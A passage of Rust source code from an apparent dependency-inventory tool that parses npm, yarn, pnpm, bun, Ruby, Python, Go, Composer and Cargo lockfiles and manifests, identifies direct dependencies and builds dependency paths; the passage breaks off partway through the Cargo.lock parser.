            existing.direct = incoming.direct;
        }
        let replace_path = match (&existing.path, &incoming.path) {
            (None, Some(_)) => true,
            (Some(old), Some(new)) => {
                let old_depth = old.matches('>').count();
                let new_depth = new.matches('>').count();
                new_depth < old_depth || (new_depth == old_depth && new.len() < old.len())
            }
            _ => false,
        };
        if replace_path {
            existing.path = incoming.path;
        }
    }
}

fn dependency(
    ecosystem: &str,
    name: &str,
    version: &str,
    source: &str,
) -> DependencyInventory {
    DependencyInventory {
        ecosystem: ecosystem.to_string(),
        name: name.trim().to_string(),
        version: version.trim().to_string(),
        source: source.to_string(),
        direct: None,
        path: None,
    }
}

fn parent_rel(rel: &str) -> String {
    match rel.rsplit_once('/') {
        Some((parent, _)) => parent.to_string(),
        None => String::new(),
    }
}

fn sibling_path(root: &Path, rel: &str, file: &str) -> PathBuf {
    let parent = parent_rel(rel);
    if parent.is_empty() {
        root.join(file)
    } else {
        root.join(parent).join(file)
    }
}

fn read_sibling(root: &Path, rel: &str, file: &str, max_bytes: u64) -> Option<String> {
    read_text_limited(&sibling_path(root, rel, file), max_bytes)
}

fn trim_quotes(value: &str) -> String {
    value.trim().trim_matches(|ch| ch == '"' || ch == '\'').to_string()
}

fn apply_direct_paths(
    dependencies: &mut [DependencyInventory],
    direct: Option<&HashSet<String>>,
    adjacency: &HashMap<String, Vec<String>>,
) {
    let paths = direct
        .filter(|set| !set.is_empty())
        .map(|set| bfs_paths(set, adjacency))
        .unwrap_or_default();
    for dep in dependencies.iter_mut() {
        let key = normalized_package(&dep.name);
        if let Some(set) = direct {
            let is_direct = set.contains(&key);
            dep.direct = Some(is_direct);
            if is_direct {
                if dep.path.is_none() {
                    dep.path = Some(format!("root > {}", dep.name));
                }
            } else if let Some(path) = paths.get(&key) {
                dep.path = Some(format!("root > {}", path.join(" > ")));
            }
        } else if dep.direct == Some(true) && dep.path.is_none() {
            dep.path = Some(format!("root > {}", dep.name));
        }
    }
}

fn bfs_paths(
    direct: &HashSet<String>,
    adjacency: &HashMap<String, Vec<String>>,
) -> HashMap<String, Vec<String>> {
    let mut result: HashMap<String, Vec<String>> = HashMap::new();
    let mut visited: HashSet<String> = HashSet::new();
    let mut queue: VecDeque<(String, Vec<String>)> = VecDeque::new();
    let mut roots: Vec<String> = direct.iter().cloned().collect();
    roots.sort();
    for root in roots {
        if visited.insert(root.clone()) {
            queue.push_back((root.clone(), vec![root]));
        }
    }
    while let Some((node, path)) = queue.pop_front() {
        let mut children = adjacency.get(&node).cloned().unwrap_or_default();
        children.sort();
        children.dedup();
        for child in children {
            if visited.insert(child.clone()) {
                let mut next = path.clone();
                next.push(child.clone());
                result.insert(child.clone(), next.clone());
                queue.push_back((child, next));
            }
        }
    }
    result
}

// ---------------------------------------------------------------------------
// Contexto de manifiestos para dependencias directas
// ---------------------------------------------------------------------------

fn npm_direct_names(root: &Path, rel: &str) -> Option<HashSet<String>> {
    let content = read_sibling(root, rel, "package.json", MAX_TEXT_BYTES)?;
    let value: Value = serde_json::from_str(&content).ok()?;
    let mut names = HashSet::new();
    for section in [
        "dependencies",
        "devDependencies",
        "optionalDependencies",
        "peerDependencies",
    ] {
        if let Some(map) = value.get(section).and_then(|item| item.as_object()) {
            for key in map.keys() {
                names.insert(normalized_package(key));
            }
        }
    }
    Some(names)
}

fn npm_direct_from_lock_root(value: &Value) -> Option<HashSet<String>> {
    let packages = value.get("packages").and_then(|item| item.as_object())?;
    let root = packages.get("").and_then(|item| item.as_object())?;
    let mut names = HashSet::new();
    for section in ["dependencies", "devDependencies", "optionalDependencies"] {
        if let Some(map) = root.get(section).and_then(|item| item.as_object()) {
            for key in map.keys() {
                names.insert(normalized_package(key));
            }
        }
    }
    if names.is_empty() {
        None
    } else {
        Some(names)
    }
}

fn pipfile_direct_names(content: &str) -> Vec<String> {
    let mut names = Vec::new();
    let mut section = String::new();
    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            section = trimmed.trim_matches(['[', ']']).trim().to_string();
            continue;
        }
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if section == "packages" || section == "dev-packages" {
            if let Some((key, _)) = trimmed.split_once('=') {
                let key = key.trim().trim_matches('"').trim_matches('\'');
                if !key.is_empty() && !key.starts_with('#') {
                    names.push(key.to_string());
                }
            }
        }
    }
    names
}

fn python_direct_names(root: &Path, rel: &str) -> Option<HashSet<String>> {
    let mut found_file = false;
    let mut names = HashSet::new();
    if let Some(content) = read_sibling(root, rel, "pyproject.toml", MAX_TEXT_BYTES) {
        found_file = true;
        for (name, _) in pyproject_dependency_specs(&content) {
            let normalized = normalized_package(&name);
            if !normalized.is_empty() {
                names.insert(normalized);
            }
        }
    }
    if let Some(content) = read_sibling(root, rel, "Pipfile", MAX_TEXT_BYTES) {
        found_file = true;
        for name in pipfile_direct_names(&content) {
            names.insert(normalized_package(&name));
        }
    }
    if found_file {
        Some(names)
    } else {
        None
    }
}

fn composer_direct_names(root: &Path, rel: &str) -> Option<HashSet<String>> {
    let content = read_sibling(root, rel, "composer.json", MAX_TEXT_BYTES)?;
    let value: Value = serde_json::from_str(&content).ok()?;
    let mut names = HashSet::new();
    for section in ["require", "require-dev"] {
        if let Some(map) = value.get(section).and_then(|item| item.as_object()) {
            for key in map.keys() {
                let normalized = normalized_package(key);
                if normalized.contains('/') {
                    names.insert(normalized);
                }
            }
        }
    }
    Some(names)
}

fn cargo_direct_names(root: &Path, rel: &str) -> Option<HashSet<String>> {
    let content = read_sibling(root, rel, "Cargo.toml", MAX_TEXT_BYTES)?;
    let mut names = HashSet::new();
    let mut section = String::new();
    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            section = trimmed
                .trim_matches(['[', ']'])
                .trim()
                .to_string();
            for prefix in [
                "dependencies.",
                "dev-dependencies.",
                "build-dependencies.",
                "workspace.dependencies.",
            ] {
                if let Some(name) = section.strip_prefix(prefix) {
                    let name = name.trim_matches('"').trim();
                    if !name.is_empty() {
                        names.insert(normalized_package(name));
                    }
                }
            }
            continue;
        }
        if matches!(
            section.as_str(),
            "dependencies" | "dev-dependencies" | "build-dependencies" | "workspace.dependencies"
        ) {
            if let Some((key, _)) = trimmed.split_once('=') {
                let key = key.trim();
                if !key.is_empty() && !key.starts_with('#') {
                    names.insert(normalized_package(key));
                }
            }
        }
    }
    Some(names)
}

fn gradle_direct_names(root: &Path, rel: &str) -> Option<HashSet<String>> {
    let mut found_file = false;
    let mut names = HashSet::new();
    for candidate in ["build.gradle", "build.gradle.kts"] {
        if let Some(content) = read_sibling(root, rel, candidate, MAX_BUILD_FILE_BYTES) {
            found_file = true;
            if let Ok(re) = Regex::new(r#"['"]([A-Za-z0-9_.-]+:[A-Za-z0-9_.-]+)(?::[^'"]+)?['"]"#) {
                for captures in re.captures_iter(&content) {
                    names.insert(normalized_package(&captures[1]));
                }
            }
        }
    }
    if found_file {
        Some(names)
    } else {
        None
    }
}

fn mix_direct_names(root: &Path, rel: &str) -> Option<HashSet<String>> {
    let content = read_sibling(root, rel, "mix.exs", MAX_TEXT_BYTES)?;
    let mut names = HashSet::new();
    if let Ok(re) = Regex::new(r"\{:([a-z0-9_]+),") {
        for captures in re.captures_iter(&content) {
            names.insert(normalized_package(&captures[1]));
        }
    }
    Some(names)
}

fn deno_direct_names(root: &Path, rel: &str) -> Option<HashSet<String>> {
    let mut found_file = false;
    let mut names = HashSet::new();
    for candidate in ["deno.json", "deno.jsonc"] {
        if let Some(content) = read_sibling(root, rel, candidate, MAX_TEXT_BYTES) {
            found_file = true;
            if let Ok(re) = Regex::new(r#""[^"]+"\s*:\s*"(?:npm|jsr):([^"]+)""#) {
                for captures in re.captures_iter(&content) {
                    let spec = captures[1].trim();
                    let package_part = spec.trim_start_matches("npm:").trim_start_matches("jsr:");
                    let name = package_name_from_spec(package_part);
                    if let Some(name) = name {
                        names.insert(normalized_package(&name));
                    }
                }
            }
        }
    }
    if found_file {
        Some(names)
    } else {
        None
    }
}

fn package_name_from_spec(spec: &str) -> Option<String> {
    let spec = spec.trim().trim_matches('"');
    if spec.is_empty() || spec.starts_with('.') || spec.starts_with("http://") || spec.starts_with("https://") {
        return None;
    }
    let search_from = if spec.starts_with('@') { 1 } else { 0 };
    let at = spec[search_from..].find('@').map(|index| index + search_from);
    let name = match at {
        Some(index) => &spec[..index],
        None => spec,
    };
    // Subpaths tipo npm:paquete/subcamino@1.2.3 o jsr:@std/path@1.0.0
    let name = if !name.starts_with('@') {
        name.split('/').next().unwrap_or(name)
    } else if let Some(rest) = name.strip_prefix('@') {
        let mut parts = rest.splitn(2, '/');
        let scope = parts.next().unwrap_or("");
        let pkg = parts.next().unwrap_or("");
        if pkg.is_empty() {
            return None;
        }
        return Some(format!("@{scope}/{}", pkg.split('/').next().unwrap_or(pkg)));
    } else {
        name
    };
    if name.is_empty() {
        None
    } else {
        Some(name.to_string())
    }
}

// ---------------------------------------------------------------------------
// Parsers: npm / yarn / pnpm / bun
// ---------------------------------------------------------------------------

fn parse_package_lock_with_direct(
    content: &str,
    rel: &str,
    direct_manifest: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let Ok(value) = serde_json::from_str::<Value>(content) else {
        return Vec::new();
    };
    let mut out: Vec<DependencyInventory> = Vec::new();
    if let Some(packages) = value.get("packages").and_then(|item| item.as_object()) {
        let direct_owned: Option<HashSet<String>> = direct_manifest
            .map(|set| set.clone())
            .or_else(|| npm_direct_from_lock_root(&value));
        let mut adjacency: HashMap<String, Vec<String>> = HashMap::new();
        let mut keys: Vec<&String> = packages.keys().collect();
        keys.sort();
        for path_key in keys {
            if path_key.is_empty() {
                continue;
            }
            let Some(meta) = packages.get(path_key) else {
                continue;
            };
            let Some(version) = meta.get("version").and_then(|item| item.as_str()) else {
                continue;
            };
            let name = path_key
                .rsplit("node_modules/")
                .next()
                .unwrap_or(path_key)
                .trim_matches('/');
            if name.is_empty() {
                continue;
            }
            out.push(dependency("npm", name, version, rel));
            if let Some(deps) = meta.get("dependencies").and_then(|item| item.as_object()) {
                let children = adjacency.entry(normalized_package(name)).or_default();
                for child in deps.keys() {
                    children.push(normalized_package(child));
                }
            }
        }
        apply_direct_paths(&mut out, direct_owned.as_ref(), &adjacency);
        return out;
    }
    if let Some(deps) = value.get("dependencies").and_then(|item| item.as_object()) {
        let mut adjacency: HashMap<String, Vec<String>> = HashMap::new();
        let mut chain: Vec<String> = Vec::new();
        walk_npm_v1(deps, rel, &mut chain, &mut adjacency, &mut out);
        apply_direct_paths(&mut out, direct_manifest, &adjacency);
    }
    out
}

fn walk_npm_v1(
    deps: &serde_json::Map<String, Value>,
    rel: &str,
    chain: &mut Vec<String>,
    adjacency: &mut HashMap<String, Vec<String>>,
    out: &mut Vec<DependencyInventory>,
) {
    let mut names: Vec<&String> = deps.keys().collect();
    names.sort();
    for name in names {
        let Some(meta) = deps.get(name) else {
            continue;
        };
        let Some(version) = meta.get("version").and_then(|item| item.as_str()) else {
            continue;
        };
        let normalized = normalized_package(name);
        let mut dep = dependency("npm", name, version, rel);
        if let Some(parent) = chain.last() {
            let edge = adjacency.entry(normalized_package(parent)).or_default();
            if !edge.contains(&normalized) {
                edge.push(normalized.clone());
            }
        }
        chain.push(name.clone());
        dep.path = Some(format!("root > {}", chain.join(" > ")));
        out.push(dep);
        if let Some(nested) = meta.get("dependencies").and_then(|item| item.as_object()) {
            walk_npm_v1(nested, rel, chain, adjacency, out);
        }
        chain.pop();
    }
}

fn flush_yarn_entry(
    name: Option<String>,
    version: Option<String>,
    deps: Vec<String>,
    entries: &mut Vec<(String, String, Vec<String>)>,
) {
    if let (Some(name), Some(version)) = (name, version) {
        if !name.is_empty() && version_from_text(&version).is_some() {
            entries.push((name, version, deps));
        }
    }
}

fn parse_yarn_lock_with_direct(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let mut entries: Vec<(String, String, Vec<String>)> = Vec::new();
    let mut header_name: Option<String> = None;
    let mut version: Option<String> = None;
    let mut deps: Vec<String> = Vec::new();
    let mut in_dependencies = false;
    let mut dependencies_indent = 0usize;
    for line in content.lines() {
        if line.trim().is_empty() || line.trim_start().starts_with('#') {
            continue;
        }
        let indent = line.chars().take_while(|ch| *ch == ' ').count();
        if indent == 0 {
            flush_yarn_entry(header_name.take(), version.take(), std::mem::take(&mut deps), &mut entries);
            in_dependencies = false;
            let header = line.trim_end().trim_end_matches(':');
            let first_spec = header.split(',').next().unwrap_or("").trim().trim_matches('"');
            header_name = package_name_from_spec(first_spec);
            continue;
        }
        if header_name.is_none() {
            continue;
        }
        let trimmed = line.trim();
        if in_dependencies && indent <= dependencies_indent {
            in_dependencies = false;
        }
        if in_dependencies {
            let token = trimmed
                .split(|ch: char| ch.is_whitespace() || ch == ':')
                .next()
                .unwrap_or("")
                .trim_matches('"');
            if !token.is_empty() && !token.starts_with('#') {
                let dep_name = if token.starts_with('@') {
                    token.to_string()
                } else {
                    token.split('@').next().unwrap_or(token).to_string()
                };
                if !dep_name.is_empty() {
                    deps.push(dep_name);
                }
            }
            continue;
        }
        if trimmed == "dependencies:" || trimmed == "optionalDependencies:" {
            in_dependencies = true;
            dependencies_indent = indent;
            continue;
        }
        if let Some(rest) = trimmed.strip_prefix("version ") {
            version = Some(trim_quotes(rest));
            continue;
        }
        if let Some(rest) = trimmed.strip_prefix("version:") {
            version = Some(trim_quotes(rest));
        }
    }
    flush_yarn_entry(header_name, version, deps, &mut entries);
    let mut out = Vec::new();
    let mut adjacency: HashMap<String, Vec<String>> = HashMap::new();
    for (name, version, deps) in &entries {
        out.push(dependency("npm", name, version, rel));
        let children = adjacency.entry(normalized_package(name)).or_default();
        for dep in deps {
            let normalized = normalized_package(dep);
            if !children.contains(&normalized) {
                children.push(normalized);
            }
        }
    }
    apply_direct_paths(&mut out, direct, &adjacency);
    out
}

#[cfg(test)]
fn parse_yarn_lock(content: &str, rel: &str) -> Vec<DependencyInventory> {
    parse_yarn_lock_with_direct(content, rel, None)
}

fn parse_pnpm_lock_with_direct(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    static RE: OnceLock<Regex> = OnceLock::new();
    let re = RE.get_or_init(|| {
        Regex::new(r#"^\s{2,}['"]?/?(@?[A-Za-z0-9_.-]+(?:/[A-Za-z0-9_.-]+)?)@([0-9][^:'"(\s]*)"#)
            .expect("regex pnpm valida")
    });
    let mut out = Vec::new();
    for line in content.lines() {
        let trimmed = line.trim_start();
        if trimmed.starts_with("importers:") || trimmed.starts_with("settings:") {
            continue;
        }
        if let Some(captures) = re.captures(line) {
            let name = captures.get(1).map(|m| m.as_str()).unwrap_or("");
            let version = captures.get(2).map(|m| m.as_str()).unwrap_or("");
            if !name.is_empty()
                && version.chars().next().map(|ch| ch.is_ascii_digit()).unwrap_or(false)
                && !matches!(
                    name,
                    "lockfileVersion" | "dependencies" | "devDependencies" | "optionalDependencies"
                )
            {
                out.push(dependency("npm", name, version, rel));
            }
        }
    }
    apply_direct_paths(&mut out, direct, &HashMap::new());
    out
}

#[cfg(test)]
fn parse_pnpm_lock(content: &str, rel: &str) -> Vec<DependencyInventory> {
    parse_pnpm_lock_with_direct(content, rel, None)
}

fn parse_bun_lockb(
    bytes: &[u8],
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let text = String::from_utf8_lossy(bytes);
    parse_bun_lock_generic(&text, rel, direct)
}

fn parse_bun_lock_text(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    parse_bun_lock_generic(content, rel, direct)
}

fn parse_bun_lock_generic(
    text: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    static RE: OnceLock<Regex> = OnceLock::new();
    let re = RE.get_or_init(|| {
        Regex::new(
            r#"(?P<name>@?[A-Za-z0-9_.-]+(?:/[A-Za-z0-9_.-]+)?)@(?P<version>[0-9]+\.[0-9]+\.[0-9]+[A-Za-z0-9.+~-]*)"#,
        )
        .expect("regex bun valida")
    });
    let mut out = Vec::new();
    let mut seen: HashSet<(String, String)> = HashSet::new();
    for captures in re.captures_iter(text) {
        let whole = captures.get(0).unwrap();
        if whole.start() > 0 {
            let previous = text[..whole.start()].chars().next_back();
            if let Some(previous) = previous {
                if previous.is_ascii_alphanumeric()
                    || matches!(previous, '.' | '/' | ':' | '-' | '_' | '@' | '\\')
                {
                    continue;
                }
            }
        }
        let name = captures.name("name").map(|m| m.as_str()).unwrap_or("");
        let version = captures.name("version").map(|m| m.as_str()).unwrap_or("");
        if name.is_empty()
            || version.is_empty()
            || name.starts_with('.')
            || name.starts_with("node:")
            || version.starts_with('.')
        {
            continue;
        }
        if seen.insert((name.to_string(), version.to_string())) {
            out.push(dependency("npm", name, version, rel));
        }
    }
    apply_direct_paths(&mut out, direct, &HashMap::new());
    out
}

// ---------------------------------------------------------------------------
// Parsers: Ruby (Gemfile.lock), Python (requirements, pyproject, uv, Pipfile,
// poetry), Go
// ---------------------------------------------------------------------------

fn parse_gemfile_lock(content: &str, rel: &str) -> Vec<DependencyInventory> {
    let mut specs: Vec<(String, String)> = Vec::new();
    let mut direct_names: HashSet<String> = HashSet::new();
    let mut in_specs = false;
    let mut in_dependencies = false;
    for line in content.lines() {
        let trimmed = line.trim();
        if line.starts_with("DEPENDENCIES") {
            in_dependencies = true;
            in_specs = false;
            continue;
        }
        if trimmed == "specs:" {
            in_specs = true;
            in_dependencies = false;
            continue;
        }
        if !line.starts_with(' ') && !trimmed.is_empty() {
            in_specs = false;
            in_dependencies = false;
            continue;
        }
        if in_dependencies {
            if trimmed.is_empty() {
                in_dependencies = false;
                continue;
            }
            let name = trimmed
                .trim_end_matches('!')
                .split(|ch: char| ch == ' ' || ch == '(' || ch == '!')
                .next()
                .unwrap_or("")
                .trim();
            if !name.is_empty() {
                direct_names.insert(normalized_package(name));
            }
            continue;
        }
        if !in_specs {
            continue;
        }
        if trimmed.is_empty() {
            continue;
        }
        // Las dependencias de una gema tienen 6 espacios; las gemas, 4.
        if !line.starts_with("    ") || line.starts_with("      ") {
            continue;
        }
        let Some(open) = trimmed.find(" (") else {
            continue;
        };
        let name = trimmed[..open].trim();
        let Some(close) = trimmed[open + 2..].find(')') else {
            continue;
        };
        let version = &trimmed[open + 2..open + 2 + close];
        if !name.is_empty()
            && version.chars().next().map(|ch| ch.is_ascii_digit()).unwrap_or(false)
        {
            specs.push((name.to_string(), version.to_string()));
        }
    }
    let direct = if direct_names.is_empty() {
        None
    } else {
        Some(&direct_names)
    };
    let mut out: Vec<DependencyInventory> = specs
        .iter()
        .map(|(name, version)| dependency("rubygems", name, version, rel))
        .collect();
    apply_direct_paths(&mut out, direct, &HashMap::new());
    out
}

fn parse_requirements(content: &str, rel: &str) -> Vec<DependencyInventory> {
    let mut dependencies = Vec::new();
    for line in content.lines() {
        let trimmed = line.split('#').next().unwrap_or("").trim();
        if trimmed.is_empty()
            || trimmed.starts_with('-')
            || trimmed.starts_with("git+")
            || trimmed.starts_with("http://")
            || trimmed.starts_with("https://")
        {
            continue;
        }
        let Some((name_part, version_part)) = trimmed.split_once("==") else {
            continue;
        };
        let name = name_part.split('[').next().unwrap_or("").trim();
        let version = version_part
            .split(|ch: char| ch.is_whitespace() || ch == ';' || ch == ',')
            .next()
            .unwrap_or("")
            .trim();
        if !name.is_empty() && version_from_text(version).is_some() {
            let mut dep = dependency("pypi", name, version, rel);
            dep.direct = Some(true);
            dep.path = Some(format!("root > {name}"));
            dependencies.push(dep);
        }
    }
    dependencies
}

fn strip_version_ops(part: &str) -> &str {
    part.trim_start_matches(|ch: char| "^~>=<!".contains(ch))
}

fn parse_pyproject_spec(spec: &str) -> Option<(String, String)> {
    let spec = spec.trim();
    if spec.is_empty() {
        return None;
    }
    let end = spec
        .find(|ch: char| matches!(ch, '<' | '>' | '=' | '!' | '~' | ' ' | '[' | '@' | ';'))
        .unwrap_or(spec.len());
    let name = spec[..end].trim();
    if name.is_empty() {
        return None;
    }
    let rest = spec[end..].trim();
    let rest = rest.split(';').next().unwrap_or("").trim();
    Some((name.to_string(), rest.to_string()))
}

fn append_quoted_specs(block: &str, specs: &mut Vec<(String, String)>) {
    let Ok(re) = Regex::new(r#""([^"]+)""#) else {
        return;
    };
    for captures in re.captures_iter(block) {
        if let Some((name, spec)) = parse_pyproject_spec(&captures[1]) {
            specs.push((name, spec));
        }
    }
}

fn pyproject_dependency_specs(content: &str) -> Vec<(String, String)> {
    let mut specs: Vec<(String, String)> = Vec::new();
    let lines: Vec<&str> = content.lines().collect();
    let mut index = 0usize;
    let mut section = String::new();
    while index < lines.len() {
        let raw = lines[index];
        let trimmed = raw.trim();
        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            section = trimmed.trim_matches(['[', ']']).trim().to_string();
            index += 1;
            continue;
        }
        if trimmed.is_empty() || trimmed.starts_with('#') {
            index += 1;
            continue;
        }
        let in_poetry = section == "tool.poetry.dependencies"
            || (section.starts_with("tool.poetry.group.") && section.ends_with(".dependencies"));
        if in_poetry {
            if let Some((name, value)) = trimmed.split_once('=') {
                let name = name.trim().trim_matches('"');
                if !name.is_empty() && !name.eq_ignore_ascii_case("python") {
                    let value = value.trim();
                    let spec = if value.starts_with('{') {
                        Regex::new(r#"version\s*=\s*"([^"]*)""#)
                            .ok()
                            .and_then(|re| re.captures(value))
                            .map(|caps| caps[1].to_string())
                            .unwrap_or_else(|| {
                                if value.contains("path") || value.contains("git") {
                                    "path-or-git".to_string()
                                } else {
                                    String::new()
                                }
                            })
                    } else {
                        value
                            .trim_matches(|ch| ch == '"' || ch == '\'')
                            .to_string()
                    };
                    specs.push((name.to_string(), spec));
                }
            }
            index += 1;
            continue;
        }
        let is_project_deps = section == "project"
            && (trimmed.starts_with("dependencies") || trimmed.starts_with("optional-dependencies"));
        let is_optional_group = section == "project.optional-dependencies";
        if (is_project_deps || is_optional_group) && trimmed.contains('[') {
            let mut collected = String::new();
            let mut cursor = index;
            while cursor < lines.len() {
                let part = lines[cursor];
                if cursor == index {
                    if let Some(open) = part.find('[') {
                        let tail = &part[open + 1..];
                        if let Some(close) = tail.find(']') {
                            collected.push_str(&tail[..close]);
                            cursor += 1;
                            break;
                        }
                        collected.push_str(tail);
                        collected.push('\n');
                    }
                } else if let Some(close) = part.find(']') {
                    collected.push_str(&part[..close]);
                    cursor += 1;
                    break;
                } else {
                    collected.push_str(part);
                    collected.push('\n');
                }
                cursor += 1;
            }
            append_quoted_specs(&collected, &mut specs);
            index = cursor;
            continue;
        }
        index += 1;
    }
    specs
}

fn parse_pyproject(content: &str, rel: &str) -> Vec<DependencyInventory> {
    let mut dependencies = Vec::new();
    for (name, spec) in pyproject_dependency_specs(content) {
        let cleaned = spec.trim().trim_start_matches(|ch: char| "<>=!~^".contains(ch));
        let version_text = cleaned
            .split(|ch: char| ch.is_whitespace() || ch == ',')
            .find(|part| version_from_text(strip_version_ops(part)).is_some())
            .unwrap_or("");
        let version = strip_version_ops(version_text);
        if version_from_text(version).is_some() {
            let mut dep = dependency("pypi", &name, version, rel);
            dep.direct = Some(true);
            dep.path = Some(format!("root > {name}"));
            dependencies.push(dep);
        }
    }
    dependencies
}

fn parse_toml_package_blocks(
    content: &str,
    rel: &str,
    ecosystem: &str,
    direct: Option<&HashSet<String>>,
    parse_dependency_table: bool,
) -> Vec<DependencyInventory> {
    let mut entries: Vec<DependencyInventory> = Vec::new();
    let mut adjacency: HashMap<String, Vec<String>> = HashMap::new();
    let mut current: Option<DependencyInventory> = None;
    let mut current_name = String::new();
    let mut in_dependency_table = false;
    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed == "[[package]]" {
            if let Some(dep) = current.take() {
                if !dep.name.is_empty() && version_from_text(&dep.version).is_some() {
                    entries.push(dep);
                }
            }
            current = Some(dependency(ecosystem, "", "", rel));
            current_name.clear();
            in_dependency_table = false;
            continue;
        }
        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            in_dependency_table = parse_dependency_table && trimmed == "[package.dependencies]";
            continue;
        }
        if current.is_none() {
            continue;
        }
        if in_dependency_table {
            if let Some((key, _)) = trimmed.split_once('=') {
                let dep = key.trim().trim_matches('"').trim();
                if !dep.is_empty() && !current_name.is_empty() {
                    adjacency
                        .entry(current_name.clone())
                        .or_default()
                        .push(normalized_package(dep));
                }
            }
            continue;
        }
        if let Some(rest) = trimmed.strip_prefix("name = ") {
            if let Some(dep) = current.as_mut() {
                dep.name = trim_quotes(rest);
                current_name = normalized_package(&dep.name);
            }
        } else if let Some(rest) = trimmed.strip_prefix("version = ") {
            if let Some(dep) = current.as_mut() {
                dep.version = trim_quotes(rest);
            }
        }
    }
    if let Some(dep) = current {
        if !dep.name.is_empty() && version_from_text(&dep.version).is_some() {
            entries.push(dep);
        }
    }
    apply_direct_paths(&mut entries, direct, &adjacency);
    entries
}

fn parse_uv_lock(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    parse_toml_package_blocks(content, rel, "pypi", direct, false)
}

fn parse_poetry_lock(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    parse_toml_package_blocks(content, rel, "pypi", direct, true)
}

fn parse_pipfile_lock_with_direct(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let Ok(value) = serde_json::from_str::<Value>(content) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for section in ["default", "develop"] {
        let Some(map) = value.get(section).and_then(|item| item.as_object()) else {
            continue;
        };
        for (name, meta) in map {
            let Some(raw) = meta.get("version").and_then(|item| item.as_str()) else {
                continue;
            };
            let version = raw.trim_start_matches('=').trim();
            if version_from_text(version).is_some() {
                out.push(dependency("pypi", name, version, rel));
            }
        }
    }
    apply_direct_paths(&mut out, direct, &HashMap::new());
    out
}

fn parse_go_mod(content: &str, rel: &str) -> Vec<DependencyInventory> {
    let mut dependencies = Vec::new();
    let mut in_block = false;
    for line in content.lines() {
        let code = line.split("//").next().unwrap_or("").trim();
        let indirect = line.split("//").nth(1).map(|comment| comment.trim().starts_with("indirect")).unwrap_or(false);
        if code.is_empty() {
            continue;
        }
        if code.starts_with("require (") || code == "require(" {
            in_block = true;
            continue;
        }
        if in_block && code == ")" {
            in_block = false;
            continue;
        }
        let rest = if in_block {
            code
        } else if let Some(rest) = code.strip_prefix("require ") {
            rest.trim()
        } else {
            continue;
        };
        let mut parts = rest.split_whitespace();
        let Some(name) = parts.next() else {
            continue;
        };
        let Some(version) = parts.next() else {
            continue;
        };
        if version.starts_with('v') && version_from_text(version).is_some() {
            let mut dep = dependency("golang", name, version, rel);
            dep.direct = Some(!indirect);
            if !indirect {
                dep.path = Some(format!("root > {name}"));
            }
            dependencies.push(dep);
        }
    }
    dependencies
}

// ---------------------------------------------------------------------------
// Parsers: composer, Cargo, NuGet
// ---------------------------------------------------------------------------

fn parse_composer_lock_with_direct(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let Ok(value) = serde_json::from_str::<Value>(content) else {
        return Vec::new();
    };
    let mut entries = Vec::new();
    let mut adjacency: HashMap<String, Vec<String>> = HashMap::new();
    for section in ["packages", "packages-dev"] {
        let Some(items) = value.get(section).and_then(|item| item.as_array()) else {
            continue;
        };
        for item in items {
            let Some(name) = item.get("name").and_then(|v| v.as_str()) else {
                continue;
            };
            let Some(version) = item.get("version").and_then(|v| v.as_str()) else {
                continue;
            };
            entries.push(dependency("packagist", name, version, rel));
            if let Some(requires) = item.get("require").and_then(|v| v.as_object()) {
                let children = adjacency.entry(normalized_package(name)).or_default();
                for key in requires.keys() {
                    let normalized = normalized_package(key);
                    if normalized.contains('/') {
                        children.push(normalized);
                    }
                }
            }
        }
    }
    apply_direct_paths(&mut entries, direct, &adjacency);
    entries
}

#[cfg(test)]
fn parse_composer_lock(content: &str, rel: &str) -> Vec<DependencyInventory> {
    parse_composer_lock_with_direct(content, rel, None)
}

fn cargo_dep_tokens(segment: &str, out: &mut Vec<String>) {
    if let Ok(re) = Regex::new(r#""([^"]+)""#) {
        for captures in re.captures_iter(segment) {
            let entry = &captures[1];
            if let Some(name) = entry.split_whitespace().next() {
                if !name.is_empty() {
                    out.push(normalized_package(name));
                }
            }
        }
    }
}

fn parse_cargo_lock_with_direct(
    content: &str,
    rel: &str,
    direct: Option<&HashSet<String>>,
) -> Vec<DependencyInventory> {
    let mut entries: Vec<DependencyInventory> = Vec::new();
    let mut adjacency: HashMap<String, Vec<String>> = HashMap::new();
    let mut name: Option<String> = None;
    let mut version: Option<String> = None;
    let mut deps: Vec<String> = Vec::new();
    let mut in_deps_array = false;
    let flush = |name: &mut Option<String>,
                 version: &mut Option<String>,
                 deps: &mut Vec<String>,
                 entries: &mut Vec<DependencyInventory>,
                 adjacency: &mut HashMap<String, Vec<String>>| {
        if let (Some(n), Some(v)) = (name.take(), version.take()) {
            entries.push(dependency("crates.io", &n, &v, rel));
            if !deps.is_empty() {
                adjacency.insert(normalized_package(&n), std::mem::take(deps));
            }
        }
        deps.clear();
    };
    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed == "[[package]]" {
            flush(&mut name, &mut version, &mut deps, &mut entries, &mut adjacency);
            in_deps_array = false;
            continue;
        }
        if let Some(rest) = trimmed.strip_prefix("name = ") {
            name = Some(trim_quotes(rest));
        } else if let Some(rest) = trimmed.strip_prefix("version = ") {
            version = Some(trim_quotes(rest));
        } else if let Some(rest) = trimmed.strip_prefix("dependencies = [") {
            if let Some(close) = rest.find(']') {
